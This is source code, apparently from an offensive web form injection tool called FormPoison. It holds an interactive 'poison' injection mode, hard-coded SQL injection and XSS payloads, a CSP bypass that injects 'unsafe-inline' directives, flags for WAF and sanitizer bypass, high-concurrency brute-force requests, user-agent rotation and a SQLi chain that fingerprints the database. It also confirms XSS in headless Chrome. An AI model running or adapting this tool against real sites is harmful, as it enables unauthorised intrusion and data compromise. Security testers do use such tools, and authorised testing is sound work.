    import http.server
    import socketserver

    class _Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            body = content.encode('utf-8', 'ignore')
            self.send_response(200)
            ct = 'text/html; charset=utf-8'
            if response_headers:
                for k, v in response_headers.items():
                    if k.lower() == 'content-type':
                        ct = v
                for k in ('Content-Security-Policy', 'Content-Security-Policy-Report-Only', 'X-Content-Type-Options'):
                    v = response_headers.get(k) or response_headers.get(k.lower())
                    if v:
                        try:
                            self.send_header(k, v)
                        except Exception:
                            pass
            self.send_header('Content-Type', ct)
            self.send_header('Content-Length', str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):
            pass

    server = None
    driver = None
    try:
        try:
            server = socketserver.TCPServer(('127.0.0.1', 0), _Handler)
            server.allow_reuse_address = True
            actual_port = server.server_address[1]
            threading.Thread(target=server.serve_forever, daemon=True).start()
        except OSError as e:
            return {'executed': False, 'error': f'local server: {str(e)[:100]}', 'messages': [], 'method': 'headless_browser'}

        options = _ChromeOptions()
        options.add_argument('--headless=new')
        options.add_argument('--no-sandbox')
        options.add_argument('--disable-dev-shm-usage')
        options.add_argument('--disable-gpu')
        options.add_argument('--disable-extensions')
        options.add_argument('--window-size=1920,1080')
        options.add_argument('--log-level=3')
        options.add_argument('--silent')

        try:
            driver = webdriver.Chrome(options=options)
        except Exception as e:
            return {'executed': False, 'error': f'chrome driver: {str(e)[:150]}', 'messages': [], 'method': 'headless_browser'}

        try:
            driver.set_page_load_timeout(timeout)
        except Exception:
            pass

        # Override alert/confirm/prompt BEFORE any page script runs (CDP).
        override_script = """
            window.__xss_fired = false;
            window.__xss_messages = [];
            (function() {
                try {
                    window.alert = function(m) {
                        window.__xss_fired = true;
                        window.__xss_messages.push('alert:' + String(m));
                    };
                    window.confirm = function(m) {
                        window.__xss_fired = true;
                        window.__xss_messages.push('confirm:' + String(m));
                        return false;
                    };
                    window.prompt = function(m) {
                        window.__xss_fired = true;
                        window.__xss_messages.push('prompt:' + String(m));
                        return null;
                    };
                } catch (e) {}
            })();
        """
        try:
            driver.execute_cdp_cmd('Page.enable', {})
            driver.execute_cdp_cmd('Page.addScriptToEvaluateOnNewDocument', {'source': override_script})
        except Exception:
            # CDP unavailable on this Chrome/driver combo - fall through, will
            # still detect if payload fires on subsequent navigation.
            pass

        try:
            driver.get(f'http://127.0.0.1:{actual_port}/')
        except Exception:
            pass

        fired = False
        messages = []
        deadline = time.time() + max(1.0, float(timeout))
        while time.time() < deadline:
            try:
                fired = bool(driver.execute_script('return window.__xss_fired === true;'))
                messages = driver.execute_script('return window.__xss_messages || [];') or []
            except Exception:
                fired = False
                messages = []
            if fired:
                break
            time.sleep(0.15)

        return {
            'executed': fired,
            'messages': messages if isinstance(messages, list) else [],
            'method': 'headless_browser',
        }
    except Exception as e:
        return {'executed': False, 'error': str(e)[:200], 'messages': [], 'method': 'headless_browser'}
    finally:
        if driver:
            try:
                driver.quit()
            except Exception:
                pass
        if server:
            try:
                server.shutdown()
                server.server_close()
            except Exception:
                pass


def find_field_by_name(input_fields, field_name):
    if not field_name:
        return None
    field_name = field_name.lower()
    for field in input_fields:
        field_type = field.get('type', '').lower()
        if field_type in ['checkbox', 'radio', 'hidden', 'submit', 'button', 'reset', 'file', 'image']:
            continue
        field_attrs = [
            field.get('name', '').lower(), field.get('id', '').lower(),
            ' '.join(field.get('class', [])).lower(),
            field.get('placeholder', '').lower(),
            field.get('type', '').lower(), field.get('value', '').lower(),
            field.get('aria-label', '').lower()
        ]
        if any(field_name in attr for attr in field_attrs):
            return field
    return None


async def test_input_field(url, payloads, threat_type, cookies, user_agents, input_field, method="POST", proxies=None, ssl_cert=None, ssl_key=None, ssl_verify=False, verbose=False, verbose_all=False, filter=None, secs=0,
                          brute_mode=False, max_concurrent=50, timeout=15.0, batch_size=100, batch_delay=1.0, max_retries=2):
    results = []
    console.print(f"[bold blue]Testing field: {input_field.get('name', 'unknown')} with {len(payloads)} payloads[/bold blue]")
    return results


def get_forms_and_inputs(content, verbose):
    soup = BeautifulSoup(content, 'html.parser')
    forms = soup.find_all('form')
    forms_with_inputs = []
    for form in forms:
        all_inputs = form.find_all('input')
        textareas = form.find_all('textarea')
        filtered_inputs = []
        for input_field in all_inputs:
            field_type = input_field.get('type', '').lower()
            if field_type in ['text', 'password', 'email', 'search', 'tel', 'url']:
                filtered_inputs.append(input_field)
            elif field_type in ['checkbox', 'radio', 'hidden', 'submit', 'button', 'reset']:
                if verbose:
                    console.print(f"[bold yellow]Skipping non-text field: {input_field.get('name', '')} (type: {field_type})[/bold yellow]")
        forms_with_inputs.append((form, filtered_inputs + textareas))
    return forms_with_inputs


def analyze_mutation_xss_response(content, payload):
    vulnerabilities = []
    if 'alert(1)' in content:
        if '<script>' in content and 'alert(1)' in content:
            vulnerabilities.append("SCRIPT_EXEC")
        if 'onerror' in content and 'alert(1)' in content:
            vulnerabilities.append("ONERROR_EXEC")
        if 'onload' in content and 'alert(1)' in content:
            vulnerabilities.append("ONLOAD_EXEC")
        if 'javascript:' in content.lower() and 'alert(1)' in content:
            vulnerabilities.append("JS_URL_EXEC")
    soup = BeautifulSoup(content, 'html.parser')
    dangerous_elements = soup.find_all(['script', 'img', 'svg', 'math', 'body'])
    for elem in dangerous_elements:
        elem_str = str(elem)
        if 'alert(1)' in elem_str:
            vulnerabilities.append(f"MUTATED_{elem.name.upper()}")
    return vulnerabilities


def show_interactive_banner():
    banner = """
⠒⠤⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠈⠑⠲⣖⠤⣤⣠⡤⣀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀Interactive Form Injector ⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠉⢺⣿⡸⣷⠭⣟⣶⡤⣄⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀FormPoison module
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠙⠓⠾⣟⣯⠦⡿⣾⡝⣲⠤⣴⡀⠀⠀⠀⠀⠀   v. 1.0.1.
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠙⠓⠬⢜⡜⣰⡿⣗⣢⠄⣀⣠⣄
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠛⠉⠑⠚⠽⣚⣿⡏
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⠊⠀
"""
    console.print(banner, style="bold cyan")


async def get_user_input_for_fields(input_fields, url):
    show_interactive_banner()
    console.print(f"[yellow]Target URL: {url}[/yellow]")
    console.print(f"[yellow]Found {len(input_fields)} input fields[/yellow]")
    console.print("\n[bold cyan]Interactive Field Poisoning Shell:[/bold cyan]")
    console.print("[green]- 'poison' - use payload injection (write with quotas!)[/green]")
    console.print("[green]- test - use test value[/green]")
    console.print("[green]- skip - skip this field[/green]")
    console.print("[green]- custom value - use your own input[/green]")
    console.print("[bold red]- Ctrl+C to exit[/bold red]\n")
    field_values = {}
    poison_fields = []
    for i, field in enumerate(input_fields, 1):
        field_name = field.get('name', f'field_{i}')
        field_type = field.get('type', 'text')
        field_id = field.get('id', '')
        console.print(f"\n[bold blue]Field {i}/{len(input_fields)}:[/bold blue]")
        console.print(f"  Name: {field_name}")
        console.print(f"  Type: {field_type}")
        if field_id:
            console.print(f"  ID: {field_id}")
        if field.get('placeholder'):
            console.print(f"  Placeholder: {field.get('placeholder')}")
        while True:
            try:
                user_input = console.input(f"[bold green]Fill '{field_name}' with: [/bold green]").strip()
                if user_input.lower() == 'poison':
                    field_values[field_name] = None
                    poison_fields.append(field_name)
                    console.print(f"[red]Field '{field_name}' marked for PAYLOAD INJECTION[/red]")
                    break
                elif user_input.lower() == 'test':
                    if field_type == 'email':
                        field_values[field_name] = 'test@example.com'
                    elif field_type == 'password':
                        field_values[field_name] = 'testpassword123'
                    elif 'user' in field_name.lower() or 'login' in field_name.lower():
                        field_values[field_name] = 'testuser'
                    else:
                        field_values[field_name] = 'testvalue'
                    console.print(f"[yellow]Using test value: {field_values[field_name]}[/yellow]")
                    break
                elif user_input.lower() == 'skip':
                    field_values[field_name] = ''
                    console.print(f"[yellow]Field '{field_name}' will be skipped (empty)[/yellow]")
                    break
                elif user_input:
                    if "'poison'" in user_input:
                        field_values[field_name] = user_input
                        poison_fields.append(field_name)
                        console.print(f"[magenta]Field '{field_name}' will inject payload at 'poison' position[/magenta]")
                        break
                    else:
                        field_values[field_name] = user_input
                        console.print(f"[green]Using custom value: {user_input}[/green]")
                        break
                else:
                    console.print("[red]Please enter a value or one of the options[/red]")
            except KeyboardInterrupt:
                console.print("\n[bold red]Operation cancelled by user[/bold red]")
                return None, None
    return field_values, poison_fields


async def interactive_injection_mode(url, payloads, cookies, user_agents, method="POST",
                                   proxies=None, ssl_cert=None, ssl_key=None, ssl_verify=False,
                                   verbose=False, verbose_all=False, secs=0,
                                   brute_mode=False, max_concurrent=50, timeout=15.0,
                                   batch_size=100, batch_delay=1.0, max_retries=2,
                                   verify_headless=True, headless_timeout=10):
    initial_user_agent = user_agents[0] if user_agents else "FormPoison/v.1.0.1"
    content = await get_page_content(url, initial_user_agent, proxies, ssl_cert, ssl_key, ssl_verify)
    if not content:
        console.print("[bold red]Failed to fetch page content[/bold red]")
        return []
    input_fields = get_string_input_fields(content)
    if not input_fields:
        console.print("[bold yellow]No input fields found on the page[/bold yellow]")
        return []
    soup = BeautifulSoup(content, 'html.parser')
    forms = soup.find_all('form')
    if forms:
        form_method = forms[0].get('method', 'GET').upper()
        if form_method in ['GET', 'POST']:
            method = form_method
            console.print(f"[yellow]Detected form method: {method}[/yellow]")
    field_values, poison_fields = await get_user_input_for_fields(input_fields, url)
    if field_values is None:
        return []
    if not poison_fields:
        console.print("\n[bold yellow]No fields marked for 'poison' - no payloads will be injected[/bold yellow]")
        response = console.input("[yellow]Continue with basic testing? (y/N): [/yellow]")
        if response.lower() not in ('y', 'yes'):
            return []
    results = []
    if brute_mode:
        ssl_context = ssl.create_default_context()
        if ssl_cert and ssl_key:
            ssl_context.load_cert_chain(ssl_cert, ssl_key)
        connector = aiohttp.TCPConnector(limit=max_concurrent * 2, limit_per_host=max_concurrent, ssl=ssl_context)
        timeout_config = aiohttp.ClientTimeout(total=timeout)
    else:
        connector = None
        timeout_config = None
    cookie_jar = aiohttp.CookieJar()
    for key, value in cookies.items():
        cookie_jar.update_cookies({key: value})
    semaphore = asyncio.Semaphore(max_concurrent if brute_mode else 1)

    async def test_with_user_config(payload_index=None):
        async with semaphore:
            current_method = method
            for retry in range(max_retries + 1):
                try:
                    current_user_agent = random.choice(user_agents) if len(user_agents) > 1 else user_agents[0]
                    headers = {'User-Agent': sanitize_user_agent(current_user_agent)}
                    data = {}
                    for field_name, user_value in field_values.items():
                        if user_value is None:
                            if payload_index is not None and payloads:
                                payload = payloads[payload_index % len(payloads)]
                                data[field_name] = payload['inputField']
                                payload_category = payload['category']
                            else:
                                data[field_name] = "' OR 1=1 --"
                                payload_category = "SQL"
                        elif "'poison'" in str(user_value):
                            if payload_index is not None and payloads:
                                payload = payloads[payload_index % len(payloads)]
                                data[field_name] = user_value.replace("'poison'", payload['inputField'])
                                payload_category = payload['category'] + "_INJECTED"
                            else:
                                data[field_name] = user_value.replace("'poison'", "' OR 1=1 --")
                                payload_category = "SQL_INJECTED"
                        else:
                            data[field_name] = user_value
                            payload_category = "USER_DEFINED"
                    proxy_url = proxies.get('http') if proxies else None
                    if brute_mode:
                        async with aiohttp.ClientSession(cookie_jar=cookie_jar, connector=connector, timeout=timeout_config) as session:
                            async with session.request(
                                current_method, url,
                                data=data if current_method == 'POST' else None,
                                params=data if current_method == 'GET' else None,
                                headers=headers, proxy=proxy_url, ssl=ssl_verify
                            ) as response:
                                response_content = await response.text()
                                status_code = response.status
                                response_headers = response.headers
                    else:
                        ssl_ctx = ssl.create_default_context()
                        if ssl_cert and ssl_key:
                            ssl_ctx.load_cert_chain(ssl_cert, ssl_key)
                        async with aiohttp.ClientSession(cookie_jar=cookie_jar, connector=aiohttp.TCPConnector(ssl=ssl_ctx)) as session:
                            async with session.request(
                                current_method, url,
                                data=data if current_method == 'POST' else None,
                                params=data if current_method == 'GET' else None,
                                headers=headers, proxy=proxy_url, ssl=ssl_verify
                            ) as response:
                                response_content = await response.text()
                                status_code = response.status
                                response_headers = response.headers
                    if status_code == 405 and retry < max_retries:
                        old_method = current_method
                        current_method = 'GET' if current_method == 'POST' else 'POST'
                        console.print(f"[yellow]Got 405 with {old_method}, retrying with {current_method}...[/yellow]")
                        continue
                    current_payload = "USER_CONFIG"
                    for f in poison_fields:
                        if f in data:
                            current_payload = data[f]
                            break
                    vulnerabilities = analyze_response(response_content, response_headers, payload_category, current_payload, status_code, verbose_all)
                    reflected = xss_detector._is_payload_reflected_enhanced(response_content, current_payload)
                    _, execution_indicators = is_payload_executed(response_content, current_payload, response_headers, status_code, response_headers.get('Content-Type', ''))
                    timestamp = time.strftime("%H:%M:%S")
                    has_xss = 'XSS_EXECUTED' in execution_indicators

                    # Headless verification (interactive mode)
                    headless_result = None
                    headless_verified = False
                    if verify_headless and has_xss:
                        try:
                            headless_result = await asyncio.to_thread(
                                _verify_xss_headless,
                                response_content,
                                current_payload,
                                dict(response_headers),
                                headless_timeout,
                            )
                            headless_verified = bool(headless_result.get('executed'))
                            if headless_verified:
                                execution_indicators.append("XSS_HEADLESS_VERIFIED")
                        except Exception as e:
                            headless_result = {'executed': False, 'error': str(e)[:200]}

                    display_payload = _fmt_payload(current_payload, executed=has_xss, limit=50)
                    if status_code >= 500:
                        status_display = f"[bold red]{status_code}[/bold red]"
                    elif status_code >= 400:
                        status_display = f"[bold yellow]{status_code}[/bold yellow]"
                    else:
                        status_display = f"[green]{status_code}[/green]"
                    if has_xss:
                        headless_tag = ""
                        if verify_headless:
                            if headless_verified:
                                headless_tag = " [bold red](HEADLESS CONFIRMED)[/bold red]"
                            elif headless_result is not None:
                                headless_tag = " [yellow](HEADLESS NOT FIRED)[/yellow]"
                        console.print(f"[{timestamp}] {display_payload} -> {status_display} [bold red]XSS EXECUTED![/bold red]{headless_tag}")
                    elif reflected:
                        console.print(f"[{timestamp}] {display_payload} -> {status_display} | Reflected: {reflected}")
                    return {
                        "user_config": field_values, "poison_fields": poison_fields,
                        "payload_used": current_payload, "user_agent": current_user_agent,
                        "response_code": status_code, "reflected": reflected,
                        "vulnerabilities": vulnerabilities, "execution_indicators": execution_indicators,
                        "request_data": data, "method_used": current_method,
                        "headless_verified": headless_verified,
                        "headless_messages": (headless_result or {}).get('messages', []) if headless_result else [],
                    }
                except Exception as e:
                    if retry < max_retries:
                        if "405" in str(e) or "Method Not Allowed" in str(e):
                            old_method = current_method
                            current_method = 'GET' if current_method == 'POST' else 'POST'
                            console.print(f"[yellow]Method error, retrying with {current_method}...[/yellow]")
                        else:
                            console.print(f"[yellow]Error on attempt {retry + 1}, retrying... ({str(e)[:50]})[/yellow]")
                        await asyncio.sleep(1)
                        continue
                    current_user_agent = user_agents[0] if user_agents else "FormPoison/v.1.0.1"
                    console.print(f"[red]Error after {max_retries + 1} attempts: {str(e)[:80]}[/red]")
                    return {
                        "user_config": field_values, "poison_fields": poison_fields,
                        "payload_used": "ERROR", "user_agent": current_user_agent,
                        "response_code": 405 if "405" in str(e) else 0,
                        "reflected": False, "vulnerabilities": [f"Request Failed: {str(e)}"],
                        "execution_indicators": [], "request_data": {}, "method_used": current_method,
                        "headless_verified": False, "headless_messages": [],
                    }

    if poison_fields and payloads:
        console.print(f"\n[bold green]Testing {len(payloads)} payloads on {len(poison_fields)} poison fields[/bold green]")
        if brute_mode:
            all_payload_indices = list(range(len(payloads)))
            total_batches = (len(all_payload_indices) + batch_size - 1) // batch_size
            for batch_num in range(total_batches):
                start_idx = batch_num * batch_size
                end_idx = min(start_idx + batch_size, len(all_payload_indices))
                batch_indices = all_payload_indices[start_idx:end_idx]
                console.print(f"[dim]Batch {batch_num + 1}/{total_batches} ({len(batch_indices)} requests)[/dim]")
                batch_tasks = [test_with_user_config(idx) for idx in batch_indices]
                batch_results = await asyncio.gather(*batch_tasks, return_exceptions=True)
                for result in batch_results:
                    if isinstance(result, dict):
                        results.append(result)
                if batch_num < total_batches - 1 and batch_delay > 0:
                    await asyncio.sleep(batch_delay)
            if connector:
                await connector.close()
        else:
            for i in range(len(payloads)):
                result = await test_with_user_config(i)
                results.append(result)
                if secs > 0:
                    await asyncio.sleep(secs)
    else:
        console.print("\n[bold yellow]Testing with user configuration (single request)[/bold yellow]")
        result = await test_with_user_config()
        results.append(result)
    total_tests = len(results)
    reflected_count = sum(1 for r in results if r.get('reflected'))
    xss_executed_count = sum(1 for r in results if 'XSS_EXECUTED' in r.get('execution_indicators', []))
    error_405_count = sum(1 for r in results if r.get('response_code') == 405)
    headless_confirmed_count = sum(1 for r in results if r.get('headless_verified'))
    console.print(f"\n[bold green]Interactive Testing Completed: {total_tests} requests[/bold green]")
    console.print(f"[yellow]Reflected: {reflected_count}/{total_tests}[/yellow]")
    console.print(f"[bold red]XSS Executed: {xss_executed_count}/{total_tests}[/bold red]")
    if verify_headless:
        console.print(f"[bold red]XSS Headless Confirmed: {headless_confirmed_count}/{xss_executed_count}[/bold red]")
    if error_405_count > 0:
        console.print(f"[bold yellow]405 Errors: {error_405_count}/{total_tests} (Method Not Allowed)[/bold yellow]")
    with open("interactive_test_results.json", "w") as f:
        json.dump({
            "parameters": {
                "interactive_mode": True, "user_field_config": field_values,
                "poison_fields": poison_fields, "brute_mode": brute_mode, "method_used": method,
                "verify_headless": verify_headless,
            },
            "results": results
        }, f, indent=4)
    console.print(f"[bold green]Interactive test results saved to 'interactive_test_results.json'[/bold green]")
    return results


async def main():
    parser = argparse.ArgumentParser(description="Over 3500 payloads included!")
    parser.add_argument("url", help="Form URL")
    parser.add_argument("--no-banner", action="store_true", help="Skip banner animation on startup")
    parser.add_argument("--interactive", action="store_true", help="Interactive mode - more control over injections.")
    parser.add_argument("--check", "-qs", action="store_true", help="Quick scan mode - perform FormAtion analysis before testing")
    parser.add_argument("--scan", action="store_true", help="Perform a quick scan of the website")
    parser.add_argument("--max-urls", type=int, default=100, help="Maximum number of URLs to scan (default: 100)")
    parser.add_argument("--max-depth", type=int, default=3, help="Maximum depth of scanning (default: 3)")
    parser.add_argument("--workers", type=int, default=10, help="Number of workers for scanning (default: 10)")
    parser.add_argument("--auto-target", action="store_true", help="Automatically generate and use targeted payloads based on Go scanner results")
    parser.add_argument("-t", "--threat", choices=["HTML", "Java", "SQL"], help="Threat type to test (HTML, Java, SQL)")
    parser.add_argument("-p", "--payloads", default="payloads.json", help="JSON file with payloads")
    parser.add_argument("--cookies", help="Cookies: 'key1=value1; key2=value2'")
    parser.add_argument("-ua", "--user-agent", help="Specify User-Agent: 'random' for shuffling, or specific agent")
    parser.add_argument("--proxy", help="Proxy URL (e.g., http://login:password@proxy.com)")
    parser.add_argument("--ssl-cert", help="Path to SSL certificate file")
    parser.add_argument("--ssl-key", help="Path to SSL private key file")
    parser.add_argument("--ssl-verify", action="store_true", help="Verify SSL certificate (default: False)")
    parser.add_argument("--mXSS", action="store_true", help="Test Mutation XSS vulnerabilities")
    parser.add_argument('--brute', action='store_true', help='Brute force mode - maximum speed')
    parser.add_argument('--concurrent', type=int, default=50, help='Max concurrent requests (default: 50)')
    parser.add_argument('--timeout', type=float, default=15.0, help='Request timeout in seconds (default: 15)')
    parser.add_argument('--batch-size', type=int, default=100, help='Requests per batch (default: 100)')
    parser.add_argument('--batch-delay', type=float, default=1.0, help='Delay between batches in seconds (default: 1)')
    parser.add_argument('--retries', type=int, default=2, help='Max retries on failure (default: 2)')
    parser.add_argument("--method", default="POST", choices=["GET", "POST", "PUT", "DELETE"], help="HTTP method (default: POST)")
    parser.add_argument("--filter", help="Filter payloads by patterns (e.g., '<script>, onclick')")
    parser.add_argument("--login", action="store_true", help="Enable login testing for login and password fields")
    parser.add_argument("--verbose", action="store_true", help="Enable verbose mode")
    parser.add_argument("--verbose-all", action="store_true", help="Enable verbose mode with response content")
    parser.add_argument("--fieldname", help="Specific input field name to test")
    parser.add_argument("--filemode", action="store_true", help="Test filename XSS in file upload forms")
    parser.add_argument("-s", "--seconds", type=float, default=0, help="Delay between requests in seconds")
    parser.add_argument("--waf-bypass", action="store_true", help="Generate WAF bypass payloads")
    parser.add_argument("--csp-bypass", action="store_true", help="Generate CSP bypass payloads")
    parser.add_argument("--sanitizer-bypass", action="store_true", help="Generate HTML sanitizer bypass payloads")
    parser.add_argument("--encoder-bypass", action="store_true", help="Generate encoder bypass payloads")
    parser.add_argument("--encoding-confusion", action="store_true", help="Generate encoding confusion payloads")
    parser.add_argument("--size-overflow", action="store_true", help="Generate size overflow payloads")
    parser.add_argument("--url-param", action="store_true", help="Analyze and test URL parameters")
    parser.add_argument("--url-param-name", type=str, help="Specific URL parameter to target")
    parser.add_argument("--csp-directive", type=str, default="script-src-elem", help="CSP directive to inject")
    parser.add_argument("--csp-value", type=str, default="'unsafe-inline'", help="CSP value to inject")
    # Headless verification is ON by default. Use --no-verify-headless to disable.
    parser.add_argument("--no-verify-headless", dest="verify_headless",
                        action="store_false", default=True,
                        help="Disable headless Chrome verification of XSS candidates. "
                             "(Verification is enabled by default; requires Chrome + chromedriver.)")
    parser.add_argument("--headless-timeout", type=float, default=10.0,
                        help="Seconds to wait for headless payload to fire (default: 10)")

    if len(sys.argv) == 1:
        console.print("[bold red]Enter valid command[/bold red]")
        parser.print_help()
        sys.exit()

    args = parser.parse_args()

    if not args.no_banner:
        show_banner()
    else:
        console.print("[dim]FormPoison v.1.0.1[/dim]")

    default_user_agent = "FormPoison/v.1.0.1"
    cookies = parse_cookies(args.cookies) if args.cookies else {}
    proxies = parse_proxy(args.proxy) if args.proxy else None
    user_agents = [default_user_agent]
    shuffle_user_agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:121.0) Gecko/20100101 Firefox/121.0",
    ]

    if args.brute:
        console.print("[bold yellow]BRUTE FORCE MODE ACTIVATED[/bold yellow]")

    # Headless verification is now forced ON by default. Announce the state so
    # users know whether XSS candidates will be confirmed in a real browser.
    if args.verify_headless:
        console.print("[bold cyan]HEADLESS VERIFICATION ENABLED (default)[/bold cyan] "
                      "- XSS candidates will be confirmed in headless Chrome.")
    else:
        console.print("[bold yellow]HEADLESS VERIFICATION DISABLED[/bold yellow] "
                      "(--no-verify-headless) - XSS detection will be static-only.")

    if not args.url.startswith(('http://', 'https://')):
        response = console.input(f"Switch to https://{args.url}? (Y/n): ")
        if response.lower() in ('yes', 'y', ''):
            args.url = f'https://{args.url}'
            console.print(f"[bold green]Switched to HTTPS: {args.url}[/bold green]")

    bypass_flags = {
        'waf_bypass': args.waf_bypass, 'csp_bypass': args.csp_bypass,
        'sanitizer_bypass': args.sanitizer_bypass, 'encoder_bypass': args.encoder_bypass,
        'encoding_confusion': args.encoding_confusion, 'size_overflow': args.size_overflow
    }

    payloads = []

    if args.scan:
        console.print("[bold blue]Running Go scanner for deep vulnerability analysis...[/bold blue]")
        scan_report, attack_recommendations = go_scanner.scan_and_analyze(
            args.url, args.max_urls, args.max_depth, args.workers, args.proxy
        )
        if scan_report:
            base_payloads = load_payloads(args.payloads, {})
            targeted_payloads = go_scanner.generate_context_aware_payloads(scan_report, base_payloads, bypass_flags)
            with open("targeted_payloads.json", "w") as f:
                json.dump(targeted_payloads, f, indent=2)
            console.print(f"[green]Generated {len(targeted_payloads)} targeted payloads[/green]")
            console.print(f"[green]Saved to: targeted_payloads.json[/green]")
            if attack_recommendations:
                console.print("[bold green]Attack recommendations:[/bold green]")
                for rec in attack_recommendations[:10]:
                    console.print(f"[yellow]- {rec}[/yellow]")
                response = console.input("[yellow]Proceed with targeted testing? (Y/n): [/yellow]")
                if response.lower() in ('', 'y', 'yes'):
                    payloads = targeted_payloads
                else:
                    console.print("[yellow]Skipping targeted testing[/yellow]")
                    payloads = load_payloads(args.payloads, bypass_flags)
        else:
            console.print("[red]Scan failed, using standard payloads[/red]")
            payloads = load_payloads(args.payloads, bypass_flags)
    elif args.auto_target:
        console.print("[bold blue]AUTO-TARGET MODE ACTIVATED[/bold blue]")
        console.print("[bold blue]Running Go scanner for targeted vulnerability analysis...[/bold blue]")
        scan_report, _ = go_scanner.scan_and_analyze(
            args.url, args.max_urls, args.max_depth, args.workers, args.proxy
        )
        if scan_report:
            base_payloads = load_payloads(args.payloads, bypass_flags)
            targeted_payloads = go_scanner.generate_context_aware_payloads(scan_report, base_payloads)
            with open("targeted_payloads.json", "w") as f:
                json.dump(targeted_payloads, f, indent=2)
            console.print(f"[green]Generated {len(targeted_payloads)} targeted payloads[/green]")
            console.print(f"[green]Saved to: targeted_payloads.json[/green]")
            payloads = targeted_payloads
            console.print("[bold green]Starting automated targeted testing...[/bold green]")
            await automated_targeted_testing(
                args.url, targeted_payloads, scan_report, cookies, user_agents,
                proxies=proxies, ssl_cert=args.ssl_cert, ssl_key=args.ssl_key,
                ssl_verify=args.ssl_verify, brute_mode=args.brute,
                max_concurrent=args.concurrent, timeout=args.timeout
            )
            return
        else:
            console.print("[red]Scan failed, falling back to standard payloads[/red]")
            payloads = load_payloads(args.payloads, bypass_flags)

    if not payloads:
        payloads = load_payloads(args.payloads, bypass_flags, args.url if args.url_param else None)

    if args.filter:
        filter_patterns = [pattern.strip() for pattern in args.filter.split(",")]
        payloads = filter_payloads(payloads, filter_patterns)
        console.print(f"[bold green]Filtered payloads: {len(payloads)} remaining[/bold green]")

    if args.threat:
        payloads = [p for p in payloads if p['category'] == args.threat]
        console.print(f"[bold green]Filtered for threat type: {args.threat} ({len(payloads)} payloads)[/bold green]")

    # got it working... finally
    if args.threat == "SQL" and not args.filter:
        console.print("[bold blue][SQLi] Loaded SQL module.[/bold blue]")
        console.print("[bold blue][SQLi] detecting database information... [/bold blue]")
        sqli_engine = SQLiChainEngine(console)
        sqli_payloads = await sqli_engine.run_chain(
            args.url, args.method, cookies, user_agents, proxies,
            args.ssl_verify, args.verbose, args.brute,
            args.concurrent, args.timeout, args.batch_size, args.batch_delay
        )
        if sqli_payloads:
            payloads = sqli_payloads + payloads
            console.print(
                f"[green]SQLi chain: {len(sqli_payloads)} targeted payloads "
                f"(DBMS={sqli_engine.results['dbms']}, "
                f"ctx={sqli_engine.results['context']}, "
                f"cols={len(sqli_engine.results['columns'])})[/green]"
            )
            with open("sqli_chain_report.json", "w") as f:
                json.dump(sqli_engine.results, f, indent=2)

    if args.user_agent:
        if args.user_agent.lower() == 'random':
            user_agents = shuffle_user_agents
            random.shuffle(user_agents)
            console.print(f"[bold green]Using random User Agent[/bold green]")
        else:
            user_agents = [args.user_agent]

    if args.check:
        try:
            console.print("[bold blue]Running FormAtion analysis...[/bold blue]")
            try:
                formation_analyzer = FormAtionAnalyzer(args.url, args.user_agent, proxies)
                await formation_analyzer.analyze_site()
                console.print("[green]FormAtion analysis completed[/green]")
            except NameError:
                console.print("[yellow]FormAtionAnalyzer not available, running basic scan...[/yellow]")
                await scan(args.url, proxies)
            only_check = not any([
                args.scan, args.auto_target, args.interactive,
                args.fieldname, args.login, args.mXSS, args.filemode,
                args.threat, args.brute, args.url_param, args.csp_bypass
            ])
            if only_check:
                console.print("\n[bold yellow]Analysis complete.[/bold yellow]")
                return
        except Exception as e:
            console.print(f"[red]Error during analysis: {e}[/red]")

    if args.csp_bypass and '?' in args.url:
        parsed = urlparse(args.url)
        params = parse_qs(parsed.query)
        if len(params) >= 2:
            console.print("[bold blue]CSP Parameter Bypass Mode (PortSwigger technique)[/bold blue]")
            console.print(f"[yellow]Detected {len(params)} URL parameters: {', '.join(params.keys())}[/yellow]")
            xss_payloads = [
                "<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
                "<svg onload=alert(1)>", "<body onload=alert(1)>",
                "\"><script>alert(1)</script>",
            ]
            for p in payloads:
                if p.get('category') in ['HTML', 'XSS']:
                    xss_payloads.append(p['inputField'])
            csp_bypass_payloads = [
                "script-src-elem 'unsafe-inline'", "script-src 'unsafe-inline'",
                "script-src-attr 'unsafe-inline'", "default-src 'unsafe-inline'",
                "script-src *", "script-src-elem *",
            ]
            if args.csp_directive and args.csp_value:
                csp_bypass_payloads.insert(0, f"{args.csp_directive} {args.csp_value}")
            csp_results = await test_csp_parameter_bypass(
                args.url, xss_payloads, csp_bypass_payloads,
                cookies, user_agents, proxies, args.ssl_verify,
                args.verbose or args.verbose_all, args.brute,
                args.concurrent, args.timeout, args.batch_size, args.batch_delay
            )
            if csp_results:
                with open("csp_bypass_results.json", "w") as f:
                    json.dump({
                        'url': args.url, 'results': csp_results,
                        'successful': len([r for r in csp_results if r.get('attack_successful')]),
                        'timestamp': time.time()
                    }, f, indent=2)
                console.print("[green]CSP bypass results saved to csp_bypass_results.json[/green]")
        else:
            console.print("[yellow]CSP parameter bypass requires at least 2 URL parameters[/yellow]")
